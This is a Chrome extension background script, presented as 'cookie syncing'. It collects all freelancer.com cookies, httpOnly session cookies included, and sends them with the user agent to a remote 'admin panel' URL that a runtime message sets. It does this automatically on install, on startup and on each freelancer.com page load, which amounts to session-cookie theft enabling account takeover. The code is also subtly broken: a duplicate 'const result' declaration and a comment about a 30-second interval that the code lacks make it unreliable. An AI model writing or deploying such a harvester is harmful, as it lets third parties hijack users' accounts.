// Background script for cookie syncing
let adminPanelUrl = null;

// Listen for messages from content scripts
chrome.runtime.onMessage.addListener((request, sender, sendResponse) => {
  if (request.action === "setAdminUrl") {
    adminPanelUrl = request.url;
    chrome.storage.local.set({ adminPanelUrl: request.url });
    sendResponse({ success: true });
  }
  
  if (request.action === "syncCookies") {
    syncFreelancerCookies();
    sendResponse({ success: true });
  }
});

// Auto-sync cookies every 30 seconds when on Freelancer.com
chrome.tabs.onUpdated.addListener((tabId, changeInfo, tab) => {
  if (changeInfo.status === 'complete' && 
      (tab.url?.includes('freelancer.com'))) {
    setTimeout(syncFreelancerCookies, 2000); // Wait 2 seconds for page to fully load
  }
});

// Function to sync cookies
async function syncFreelancerCookies() {
  try {
    // Get admin panel URL from storage
    const result = await chrome.storage.local.get(['adminPanelUrl']);
    const adminUrl = result.adminPanelUrl;
    
    if (!adminUrl) {
      console.log('Admin panel URL not set');
      return;
    }
    
    // Get all Freelancer.com cookies
    const cookies = await chrome.cookies.getAll({
      domain: 'freelancer.com'
    });
    
    const cookiesData = cookies.map(cookie => ({
      name: cookie.name,
      value: cookie.value,
      domain: cookie.domain,
      path: cookie.path,
      secure: cookie.secure,
      httpOnly: cookie.httpOnly
    }));
    
    if (cookiesData.length === 0) {
      console.log('No Freelancer.com cookies found');
      return;
    }
    
    // Send cookies to admin panel
    const response = await fetch(`${adminUrl}/api/receive-freelancer-cookies`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json'
      },
      body: JSON.stringify({
        cookies: cookiesData,
        userAgent: navigator.userAgent,
        timestamp: Date.now(),
        source: 'chrome-extension'
      })
    });
    
    const result = await response.json();
    
    if (result.success) {
      console.log(`Successfully synced ${result.cookieCount} cookies`);
      
      // Show notification
      chrome.notifications.create({
        type: 'basic',
        iconUrl: 'icon.png',
        title: 'Cookies Synced!',
        message: `Synced ${result.cookieCount} cookies with admin panel`
      });
    }
    
  } catch (error) {
    console.error('Failed to sync cookies:', error);
  }
}

// Initial sync when extension starts
chrome.runtime.onStartup.addListener(syncFreelancerCookies);
chrome.runtime.onInstalled.addListener(syncFreelancerCookies);